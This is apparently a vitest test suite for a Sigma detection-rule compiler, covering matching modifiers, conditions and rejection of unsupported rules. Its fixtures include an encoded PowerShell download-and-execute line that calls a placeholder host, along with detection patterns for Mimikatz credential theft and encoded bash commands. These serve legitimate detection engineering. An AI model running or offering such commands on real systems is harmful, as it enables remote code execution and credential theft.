import { describe, expect, it } from "vitest";
import { compile, parseSigma, SigmaInvalid, SigmaUnsupported } from "../src/sigma/index.ts";
import { modBase64Offset, parseSigmaString } from "../src/sigma/pattern.ts";
import { psEncode } from "../src/util/encoding.ts";
import { fx, rule } from "./fixtures/events.ts";

const m = (detection: string) => compile(parseSigma(rule(detection)));

describe("Sigma string values", () => {
  it("matches exact values case-insensitively by default", () => {
    const t = m(`  sel:\n    Image: 'C:\\Windows\\System32\\cmd.exe'\n  condition: sel`);
    expect(t(fx({ Image: "c:\\windows\\system32\\CMD.EXE", CommandLine: "x" }))).toBe(true);
    expect(t(fx({ Image: "C:\\Windows\\System32\\cmd.exe.bak", CommandLine: "x" }))).toBe(false);
  });

  it("contains, startswith and endswith", () => {
    const c = m(`  sel:\n    CommandLine|contains: 'WhoAmI'\n  condition: sel`);
    const s = m(`  sel:\n    CommandLine|startswith: 'cmd'\n  condition: sel`);
    const e = m(`  sel:\n    Image|endswith: '\\cmd.exe'\n  condition: sel`);
    expect(c(fx({ CommandLine: "cmd /c whoami /all" }))).toBe(true);
    expect(c(fx({ CommandLine: "cmd /c who ami" }))).toBe(false);
    expect(s(fx({ CommandLine: "CMD.exe /c dir" }))).toBe(true);
    expect(s(fx({ CommandLine: "x cmd" }))).toBe(false);
    expect(e(fx({ CommandLine: "x" }))).toBe(true);
    expect(e(fx({ Image: "C:\\x\\notcmd.exe", CommandLine: "x" }))).toBe(false);
  });

  it("treats * and ? as wildcards and honours escapes", () => {
    const w = m(`  sel:\n    CommandLine: '*who?mi*'\n  condition: sel`);
    expect(w(fx({ CommandLine: "cmd /c whoami" }))).toBe(true);
    expect(w(fx({ CommandLine: "cmd /c whoXmi" }))).toBe(true);
    expect(w(fx({ CommandLine: "cmd /c whomi" }))).toBe(false);
    const esc = m(`  sel:\n    CommandLine|contains: 'a\\*b'\n  condition: sel`);
    expect(esc(fx({ CommandLine: "x a*b y" }))).toBe(true);
    expect(esc(fx({ CommandLine: "x axxb y" }))).toBe(false);
    // pySigma: a backslash before a normal character is literal; a doubled backslash is one backslash.
    expect(parseSigmaString("C:\\Windows")).toEqual([{ k: "lit", s: "C:\\Windows" }]);
    expect(parseSigmaString("a\\\\b")).toEqual([{ k: "lit", s: "a\\b" }]);
    expect(parseSigmaString("end\\")).toEqual([{ k: "lit", s: "end\\" }]);
  });

  it("value lists are OR, and |all makes them AND", () => {
    const or = m(`  sel:\n    CommandLine|contains:\n      - 'alpha'\n      - 'beta'\n  condition: sel`);
    const and = m(`  sel:\n    CommandLine|contains|all:\n      - 'alpha'\n      - 'beta'\n  condition: sel`);
    expect(or(fx({ CommandLine: "beta only" }))).toBe(true);
    expect(and(fx({ CommandLine: "beta only" }))).toBe(false);
    expect(and(fx({ CommandLine: "beta and alpha" }))).toBe(true);
  });

  it("fields in a map are AND, a list of maps is OR", () => {
    const and = m(`  sel:\n    Image|endswith: '\\cmd.exe'\n    CommandLine|contains: 'whoami'\n  condition: sel`);
    const or = m(`  sel:\n    - Image|endswith: '\\powershell.exe'\n    - CommandLine|contains: 'whoami'\n  condition: sel`);
    const ev = fx({ CommandLine: "cmd /c whoami" });
    const ev2 = fx({ CommandLine: "cmd /c dir" });
    expect(and(ev)).toBe(true);
    expect(and(ev2)).toBe(false);
    expect(or(ev)).toBe(true);
    expect(or(ev2)).toBe(false);
  });

  it("cased makes the match case-sensitive", () => {
    const t = m(`  sel:\n    CommandLine|contains|cased: 'IEX'\n  condition: sel`);
    expect(t(fx({ CommandLine: "powershell IEX(x)" }))).toBe(true);
    expect(t(fx({ CommandLine: "powershell iex(x)" }))).toBe(false);
  });

  it("re is case-sensitive unless i, as in the Sigma specification and pySigma", () => {
    const cs = m(`  sel:\n    CommandLine|re: 'Invoke-[A-Z]\\w+'\n  condition: sel`);
    const ci = m(`  sel:\n    CommandLine|re|i: 'invoke-mimikatz'\n  condition: sel`);
    const inline = m(`  sel:\n    CommandLine|re: '(?i)invoke-mimikatz'\n  condition: sel`);
    expect(cs(fx({ CommandLine: "Invoke-Mimikatz" }))).toBe(true);
    expect(cs(fx({ CommandLine: "invoke-mimikatz" }))).toBe(false);
    expect(ci(fx({ CommandLine: "INVOKE-MIMIKATZ" }))).toBe(true);
    expect(inline(fx({ CommandLine: "INVOKE-MIMIKATZ" }))).toBe(true);
    const anchors = m(`  sel:\n    CommandLine|re: '\\Acmd.+dir\\Z'\n  condition: sel`);
    expect(anchors(fx({ CommandLine: "cmd /c dir" }))).toBe(true);
    expect(anchors(fx({ CommandLine: "x cmd /c dir" }))).toBe(false);
  });

  it("windash expands a word-initial dash or slash to all five dash characters", () => {
    const t = m(`  sel:\n    CommandLine|windash|contains: ' -enc '\n  condition: sel`);
    for (const d of ["-", "/", "\u2013", "\u2014", "\u2015"]) {
      expect(t(fx({ CommandLine: `powershell ${d}enc AAAA` }))).toBe(true);
    }
    expect(t(fx({ CommandLine: "powershell +enc AAAA" }))).toBe(false);
    // A dash inside a word is not a flag prefix and is not expanded.
    const mid = m(`  sel:\n    CommandLine|windash|contains: 'Invoke-Expression'\n  condition: sel`);
    expect(mid(fx({ CommandLine: "Invoke/Expression" }))).toBe(false);
    expect(mid(fx({ CommandLine: "Invoke-Expression" }))).toBe(true);
  });

  it("exists tests presence", () => {
    const yes = m(`  sel:\n    OriginalFileName|exists: true\n  condition: sel`);
    const no = m(`  sel:\n    OriginalFileName|exists: false\n  condition: sel`);
    expect(yes(fx({ CommandLine: "x", OriginalFileName: "Cmd.Exe" }))).toBe(true);
    expect(yes(fx({ CommandLine: "x" }))).toBe(false);
    expect(no(fx({ CommandLine: "x" }))).toBe(true);
  });

  it("null matches an absent field, numbers compare exactly", () => {
    const nul = m(`  sel:\n    ParentImage: null\n  condition: sel`);
    expect(nul(fx({ CommandLine: "x" }))).toBe(true);
    expect(nul(fx({ CommandLine: "x", ParentImage: "C:\\a.exe" }))).toBe(false);
    const num = m(`  sel:\n    ProcessId: 4242\n  condition: sel`);
    expect(num(fx({ CommandLine: "x", ProcessId: 4242 }))).toBe(true);
    expect(num(fx({ CommandLine: "x", ProcessId: 42 }))).toBe(false);
  });

  it("base64offset reproduces the Sigma specification's /bin/bash example", () => {
    const alts = modBase64Offset([{ k: "lit", s: "/bin/bash" }]).map((p) => (p[0] as { s: string }).s);
    expect(alts).toEqual(["L2Jpbi9iYXNo", "9iaW4vYmFza", "vYmluL2Jhc2"]);
    const t = m(`  sel:\n    CommandLine|base64offset|contains: '/bin/bash'\n  condition: sel`);
    const blob = (s: string) => btoa(s);
    expect(t(fx({ CommandLine: `x ${blob("echo /bin/bash -c id")}` }))).toBe(true);
    expect(t(fx({ CommandLine: `x ${blob("e /bin/bash -c id")}` }))).toBe(true);
    expect(t(fx({ CommandLine: `x ${blob("ec /bin/bash -c id")}` }))).toBe(true);
    expect(t(fx({ CommandLine: `x ${blob("echo /bin/zsh")}` }))).toBe(false);
  });

  it("wide|base64offset finds text inside a PowerShell -EncodedCommand payload", () => {
    const t = m(`  sel:\n    CommandLine|wide|base64offset|contains: 'DownloadString'\n  condition: sel`);
    for (const pre of ["", "a", "ab"]) {
      const payload = psEncode(`${pre}IEX (New-Object Net.WebClient).DownloadString('http://x')`);
      expect(t(fx({ CommandLine: `powershell -enc ${payload}` }))).toBe(true);
    }
    expect(t(fx({ CommandLine: `powershell -enc ${psEncode("Get-Date")}` }))).toBe(false);
  });

  it("base64 matches the whole encoded value", () => {
    const t = m(`  sel:\n    CommandLine|base64|contains: 'whoami'\n  condition: sel`);
    expect(t(fx({ CommandLine: `x ${btoa("whoami")} y` }))).toBe(true);
  });
});

describe("Sigma conditions", () => {
  const det = `  sel_a:\n    CommandLine|contains: 'alpha'\n  sel_b:\n    CommandLine|contains: 'beta'\n  filter:\n    CommandLine|contains: 'gamma'\n  _private:\n    CommandLine|contains: 'delta'\n`;
  const cond = (c: string) => compile(parseSigma(rule(det + `  condition: ${c}`)));
  const ev = (s: string) => fx({ CommandLine: s });

  it("and, or, not with not > and > or precedence", () => {
    expect(cond("sel_a and not filter")(ev("alpha"))).toBe(true);
    expect(cond("sel_a and not filter")(ev("alpha gamma"))).toBe(false);
    expect(cond("sel_a or sel_b and filter")(ev("alpha"))).toBe(true);
    expect(cond("sel_a or sel_b and filter")(ev("beta"))).toBe(false);
    expect(cond("not sel_a and sel_b")(ev("beta"))).toBe(true);
    expect(cond("not sel_a and sel_b")(ev("alpha beta"))).toBe(false);
  });

  it("parentheses override precedence", () => {
    expect(cond("(sel_a or sel_b) and filter")(ev("alpha"))).toBe(false);
    expect(cond("(sel_a or sel_b) and filter")(ev("alpha gamma"))).toBe(true);
    expect(cond("not (sel_a or sel_b)")(ev("gamma"))).toBe(true);
  });

  it("1 of / all of with wildcard patterns", () => {
    expect(cond("1 of sel_*")(ev("beta"))).toBe(true);
    expect(cond("all of sel_*")(ev("beta"))).toBe(false);
    expect(cond("all of sel_*")(ev("alpha beta"))).toBe(true);
    expect(cond("any of sel_*")(ev("alpha"))).toBe(true);
    expect(cond("1 of sel_* and not filter")(ev("alpha gamma"))).toBe(false);
  });

  it("1 of them / all of them (them excludes identifiers starting with an underscore)", () => {
    expect(cond("1 of them")(ev("gamma"))).toBe(true);
    expect(cond("1 of them")(ev("delta"))).toBe(false);
    expect(cond("all of them")(ev("alpha beta gamma"))).toBe(true);
    expect(cond("all of them")(ev("alpha beta"))).toBe(false);
  });

  it("a list of conditions is an OR", () => {
    const r = compile(parseSigma(rule(det + "  condition:\n    - sel_a\n    - sel_b")));
    expect(r(ev("beta"))).toBe(true);
    expect(r(ev("gamma"))).toBe(false);
  });
});

describe("Unsupported and invalid rules throw instead of matching", () => {
  const sel = `  sel:\n    CommandLine|contains: 'x'\n`;
  const unsupported = (d: string, extra = "") => expect(() => parseSigma(rule(d, extra))).toThrow(SigmaUnsupported);
  const invalid = (d: string) => expect(() => parseSigma(rule(d))).toThrow(SigmaInvalid);

  it("aggregations, numeric quantifiers, unknown modifiers, keywords and timeframes", () => {
    unsupported(sel + "  condition: sel | count() > 5");
    unsupported(sel + "  sel2:\n    CommandLine|contains: 'y'\n  condition: 2 of sel*");
    unsupported(`  sel:\n    CommandLine|foo: 'x'\n  condition: sel`);
    unsupported(`  sel:\n    DestinationIp|cidr: '10.0.0.0/8'\n  condition: sel`);
    unsupported(`  sel:\n    ProcessId|gt: 4\n  condition: sel`);
    unsupported(`  keywords:\n    - 'mimikatz'\n  condition: keywords`);
    unsupported(sel + "  timeframe: 5m\n  condition: sel");
    unsupported(`  sel:\n    CommandLine|utf16be|base64offset|contains: 'x'\n  condition: sel`);
    unsupported(`  sel:\n    CommandLine|contains: 7\n  condition: sel`);
  });

  it("regex constructs whose meaning differs in JavaScript", () => {
    unsupported(`  sel:\n    CommandLine|re: '\\p{L}+'\n  condition: sel`);
    unsupported(`  sel:\n    CommandLine|re: '(?x) a b'\n  condition: sel`);
    unsupported(`  sel:\n    CommandLine|re: 'a++'\n  condition: sel`);
    unsupported(`  sel:\n    CommandLine|re: '\\h'\n  condition: sel`);
    unsupported(`  sel:\n    CommandLine|re: 'a(?i)b'\n  condition: sel`);
  });

  it("multi-document collections and correlation rules", () => {
    expect(() => parseSigma(rule(sel + "  condition: sel") + "---\n" + rule(sel + "  condition: sel"))).toThrow(SigmaUnsupported);
    expect(() => parseSigma("title: c\ncorrelation:\n  type: event_count\n")).toThrow(SigmaUnsupported);
  });

  it("undefined identifiers, missing condition, empty patterns", () => {
    invalid(sel + "  condition: sel and nothere");
    invalid(sel);
    invalid(sel + "  condition: 1 of nomatch*");
    invalid(sel + "  condition: sel and");
    invalid(sel + "  condition: (sel");
  });
});

import { loadRuleset } from "../src/sigma/ruleset.ts";

describe("fieldref, fields outside the schema, and the ruleset loader", () => {
  it("fieldref compares two fields of the same event case-insensitively", () => {
    const t = m(`  sel:\n    User|fieldref: ParentUser\n  condition: sel`);
    expect(t(fx({ CommandLine: "x", User: "CORP\\Alice", ParentUser: "corp\\alice" }))).toBe(true);
    expect(t(fx({ CommandLine: "x", User: "CORP\\Alice", ParentUser: "CORP\\Bob" }))).toBe(false);
    expect(t(fx({ CommandLine: "x", User: "CORP\\Alice" }))).toBe(false);
  });

  it("a field outside the EID 1 schema evaluates as absent and is reported", () => {
    const r = parseSigma(rule(`  sel:\n    Image|endswith: '\\cmd.exe'\n  filter:\n    Provider_Name: 'X'\n  condition: sel and not filter`));
    expect(r.unknownFields).toEqual(["Provider_Name"]);
    expect(compile(r)(fx({ CommandLine: "x" }))).toBe(true);
  });

  it("the loader compiles or lists every rule, never drops one silently", () => {
    const rs = loadRuleset([
      { path: "ok.yml", text: rule(`  sel:\n    CommandLine|contains: 'a'\n  condition: sel`) },
      { path: "bad.yml", text: rule(`  sel:\n    CommandLine|cidr: 'a'\n  condition: sel`).replace("000000000001", "000000000002") },
      { path: "net.yml", text: rule(`  sel:\n    CommandLine|contains: 'a'\n  condition: sel`).replace("process_creation", "network_connection").replace("000000000001", "000000000003") },
    ]);
    expect(rs.rules.map((r) => r.id)).toEqual(["00000000-0000-4000-8000-000000000001"]);
    expect(rs.issues.map((i) => i.kind).sort()).toEqual(["logsource", "unsupported"]);
    expect(rs.total).toBe(3);
  });
});
